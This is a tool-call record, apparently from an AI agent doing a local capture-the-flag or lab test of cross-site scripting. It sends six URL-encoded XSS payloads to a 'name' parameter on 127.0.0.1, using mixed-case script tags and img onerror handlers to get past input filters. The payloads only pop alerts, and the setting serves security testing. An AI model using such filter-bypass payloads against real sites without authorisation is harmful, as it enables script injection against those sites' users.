# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":6,"packet":"GET /page?name={{params(payload)}} HTTP/1.1\r\nHost: 127.0.0.1:32816\r\n\r\n","regexp-match":"solution-text'\u003e([^\u003c]{0,150})","variables":{"payload":["%3cscript%3ealert('XSS')%3c%2fscript%3e","%3CScRiPt%3Ealert('XSS')%3C%2FsCrIpT%3E","%3cimg%20src%3dx%20onerror%3dalert('XSS')%3e","%3CscRIpt%3Ealert('XSS')%3C%2FsCRIpt%3E","%3CSCRIPT%3Ealert('XSS')%3C%2FSCRIPT%3E","%3Cimg%2Fsrc%3Dx%2Fonerror%3Dalert('XSS')%3E"]}},"identifier":"xss_case_encoding_bypass"}
```

